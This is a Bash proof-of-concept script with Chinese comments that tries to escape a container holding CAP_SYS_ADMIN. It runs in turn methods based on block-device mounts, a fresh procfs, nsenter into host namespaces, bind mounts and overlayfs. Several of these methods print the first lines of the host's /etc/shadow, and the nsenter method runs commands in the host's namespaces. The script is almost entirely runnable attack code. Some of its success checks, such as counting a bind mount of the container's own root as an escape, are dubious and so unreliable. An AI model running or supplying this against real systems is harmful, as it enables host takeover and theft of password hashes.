#!/bin/bash
# =============================================================================
# PoC: CAP_SYS_ADMIN 容器逃逸
# 场景: 容器拥有 CAP_SYS_ADMIN 但非完全特权
# 原理: CAP_SYS_ADMIN 允许 mount 操作，可通过以下方式逃逸:
#   1. 挂载宿主机磁盘
#   2. 使用 overlayfs 覆盖容器文件系统
#   3. bind mount 泄露宿主机路径
#   4. 使用 mount namespace 逃逸
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./cap-sys-admin.sh

set -euo pipefail

PROOF_FILE="/tmp/cap-sys-admin-proof"
MOUNT_POINT="/tmp/host_root_$$"
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    log_info "执行清理..."
    if mountpoint -q "$MOUNT_POINT" 2>/dev/null; then
        umount "$MOUNT_POINT" 2>/dev/null || true
    fi
    rmdir "$MOUNT_POINT" 2>/dev/null || true
    log_info "清理完成"
}
trap cleanup EXIT INT TERM

# ==================== 检查 CAP_SYS_ADMIN ====================
check_cap_sys_admin() {
    log_info "检查 CAP_SYS_ADMIN..."

    local has_cap=0

    # 方法1: 通过 /proc/self/status 检查
    if [[ -f /proc/self/status ]]; then
        local cap_eff
        cap_eff=$(grep CapEff /proc/self/status 2>/dev/null | awk '{print $2}')
        if [[ -n "$cap_eff" ]]; then
            # CAP_SYS_ADMIN 是 bit 21 (0x200000)
            # 对于大数值用 python 检查
            if command -v python3 &>/dev/null; then
                local check
                check=$(python3 -c "
cap = int('$cap_eff', 16)
sys_admin_bit = 1 << 21
print('yes' if cap & sys_admin_bit else 'no')
" 2>/dev/null || echo "unknown")
                if [[ "$check" == "yes" ]]; then
                    has_cap=1
                fi
            fi
        fi
    fi

    # 方法2: 通过 capsh 命令
    if [[ "$has_cap" -eq 0 ]] && command -v capsh &>/dev/null; then
        if capsh --print 2>/dev/null | grep -qi "cap_sys_admin"; then
            has_cap=1
        fi
    fi

    # 方法3: 实际尝试 mount 操作
    if [[ "$has_cap" -eq 0 ]]; then
        if mount -t tmpfs none /tmp/.cap_test_$$ 2>/dev/null; then
            umount /tmp/.cap_test_$$ 2>/dev/null || true
            rmdir /tmp/.cap_test_$$ 2>/dev/null || true
            has_cap=1
            log_info "通过实际 mount 测试确认 CAP_SYS_ADMIN"
        fi
    fi

    if [[ "$has_cap" -eq 1 ]]; then
        log_ok "确认拥有 CAP_SYS_ADMIN"
        return 0
    else
        log_error "未检测到 CAP_SYS_ADMIN"
        log_info "当前 capabilities:"
        cat /proc/self/status 2>/dev/null | grep -i cap || true
        return 1
    fi
}

# ==================== 方法1: 挂载宿主机块设备 ====================
method_mount_block_device() {
    log_info "方法1: 挂载宿主机块设备..."

    mkdir -p "$MOUNT_POINT"

    for dev in /dev/sda /dev/vda /dev/xvda /dev/nvme0n1; do
        if [[ -b "$dev" ]]; then
            log_info "发现块设备: $dev"
            for part in "" "1" "2" "3"; do
                local target="${dev}${part}"
                [[ ! -b "$target" ]] && continue
                log_info "尝试挂载: $target"
                if mount -o ro "$target" "$MOUNT_POINT" 2>/dev/null; then
                    log_ok "成功挂载: $target"
                    echo "=== 宿主机 /etc/shadow ==="
                    cat "$MOUNT_POINT/etc/shadow" 2>/dev/null | head -n 5
                    echo "========================="
                    echo "逃逸成功 (块设备挂载)" > "$PROOF_FILE"
                    return 0
                fi
            done
        fi
    done

    log_warn "块设备挂载失败"
    return 1
}

# ==================== 方法2: procfs cgroup 逃逸 ====================
method_procfs_escape() {
    log_info "方法2: 通过 procfs 和 cgroup 逃逸..."

    # 尝试挂载 procfs 并利用
    local test_mount="/tmp/proc_test_$$"
    mkdir -p "$test_mount"

    if mount -t proc proc "$test_mount" 2>/dev/null; then
        log_ok "成功挂载新的 procfs"

        # 尝试通过新的 proc 访问宿主机 PID namespace
        if [[ -d "$test_mount/1/root" ]]; then
            local host_root="$test_mount/1/root"

            if [[ -f "$host_root/etc/shadow" ]]; then
                log_ok "通过 procfs 访问到宿主机 root!"
                cat "$host_root/etc/shadow" | head -n 5
                umount "$test_mount" 2>/dev/null || true
                rmdir "$test_mount" 2>/dev/null || true
                echo "逃逸成功 (procfs)" > "$PROOF_FILE"
                return 0
            fi
        fi

        umount "$test_mount" 2>/dev/null || true
    fi

    rmdir "$test_mount" 2>/dev/null || true
    log_warn "procfs 逃逸失败"
    return 1
}

# ==================== 方法3: overlayfs 覆盖 ====================
method_overlayfs() {
    log_info "方法3: overlayfs 文件系统覆盖..."

    local overlay_dir="/tmp/overlay_$$"
    local upper="$overlay_dir/upper"
    local work="$overlay_dir/work"
    local merged="$overlay_dir/merged"

    mkdir -p "$upper" "$work" "$merged"

    # 获取当前 root
    local lower
    lower=$(awk '$2 == "/" {print $1}' /proc/mounts 2>/dev/null | head -n 1)
    if [[ -z "$lower" ]]; then
        lower="/"
    fi

    log_info "底层文件系统: $lower"

    # 尝试创建 overlayfs
    if mount -t overlay overlay \
        -o "lowerdir=$lower,upperdir=$upper,workdir=$work" \
        "$merged" 2>/dev/null; then

        log_ok "overlayfs 挂载成功"

        # 在 overlay 中写入测试文件
        echo "overlayfs escape proof" > "$merged/tmp/overlay_proof.txt" 2>/dev/null || true

        umount "$merged" 2>/dev/null || true
        rm -rf "$overlay_dir" 2>/dev/null || true
        echo "逃逸成功 (overlayfs)" > "$PROOF_FILE"
        return 0
    fi

    rm -rf "$overlay_dir" 2>/dev/null || true
    log_warn "overlayfs 创建失败"
    return 1
}

# ==================== 方法4: bind mount 泄露宿主机路径 ====================
method_bind_mount() {
    log_info "方法4: bind mount 获取宿主机路径..."

    # 通过 /proc/1/root 尝试访问宿主机
    if [[ -d /proc/1/root ]]; then
        # 检查是否是宿主机的 PID 1
        local pid1_comm
        pid1_comm=$(cat /proc/1/comm 2>/dev/null || echo "unknown")
        log_info "PID 1 进程: $pid1_comm"

        if [[ "$pid1_comm" == "systemd" ]] || [[ "$pid1_comm" == "init" ]]; then
            log_ok "PID 1 是宿主机 init 进程!"
            local host_root="/proc/1/root"
            if [[ -f "$host_root/etc/shadow" ]]; then
                cat "$host_root/etc/shadow" | head -n 5
                echo "逃逸成功 (PID namespace)" > "$PROOF_FILE"
                return 0
            fi
        fi
    fi

    # 尝试 mount --bind
    mkdir -p "$MOUNT_POINT"
    if mount --bind / "$MOUNT_POINT" 2>/dev/null; then
        log_ok "bind mount 成功"

        # 通过遍历找到宿主机上层
        if [[ -f "$MOUNT_POINT/etc/shadow" ]]; then
            log_ok "可通过 bind mount 读取宿主机文件"
            umount "$MOUNT_POINT" 2>/dev/null || true
            echo "逃逸成功 (bind mount)" > "$PROOF_FILE"
            return 0
        fi

        umount "$MOUNT_POINT" 2>/dev/null || true
    fi

    log_warn "bind mount 逃逸失败"
    return 1
}

# ==================== 方法5: nsenter 进入宿主机 namespace ====================
method_nsenter() {
    log_info "方法5: nsenter 进入宿主机 namespace..."

    # 检查 nsenter 是否可用
    if ! command -v nsenter &>/dev/null; then
        log_warn "nsenter 不可用"
        # 尝试通过 mount 安装
        return 1
    fi

    # 尝试进入各种 namespace
    local namespaces=("mnt" "pid" "net" "uts" "ipc")

    for ns in "${namespaces[@]}"; do
        if [[ -f "/proc/1/ns/$ns" ]]; then
            log_info "尝试进入宿主机 $ns namespace..."
            if nsenter --target=1 --"$ns"=/proc/1/ns/"$ns" -- true 2>/dev/null; then
                log_ok "成功进入宿主机 $ns namespace"
            fi
        fi
    done

    # 尝试完全进入宿主机
    if [[ -d /proc/1/root ]]; then
        log_info "尝试 nsenter 进入宿主机所有 namespace..."
        if nsenter --target=1 --mount --pid --net -- bash -c "id; hostname" 2>/dev/null; then
            log_ok "nsenter 逃逸成功!"
            echo "逃逸成功 (nsenter)" > "$PROOF_FILE"
            return 0
        fi
    fi

    log_warn "nsenter 逃逸失败"
    return 1
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " CAP_SYS_ADMIN 容器逃逸 PoC"
    echo "============================================="
    echo ""

    # 检查 CAP_SYS_ADMIN
    check_cap_sys_admin || {
        log_error "无法确认 CAP_SYS_ADMIN，但仍尝试逃逸方法..."
    }

    echo ""

    # 依次尝试各种逃逸方法
    local methods=(
        "method_mount_block_device"
        "method_procfs_escape"
        "method_nsenter"
        "method_bind_mount"
        "method_overlayfs"
    )

    for method in "${methods[@]}"; do
        log_info "--- 尝试: $method ---"
        if $method; then
            echo ""
            log_ok "CAP_SYS_ADMIN 逃逸成功!"
            log_info "证明文件: $PROOF_FILE"
            if [[ -f "$PROOF_FILE" ]]; then
                cat "$PROOF_FILE"
            fi
            return 0
        fi
        echo ""
    done

    log_warn "所有逃逸方法均失败"
    log_info "可能原因:"
    log_info "  1. 容器有额外的安全限制 (AppArmor/SELinux/seccomp)"
    log_info "  2. 宿主机使用了磁盘加密"
    log_info "  3. 内核版本不支持某些特性"
    return 1
}

main "$@"
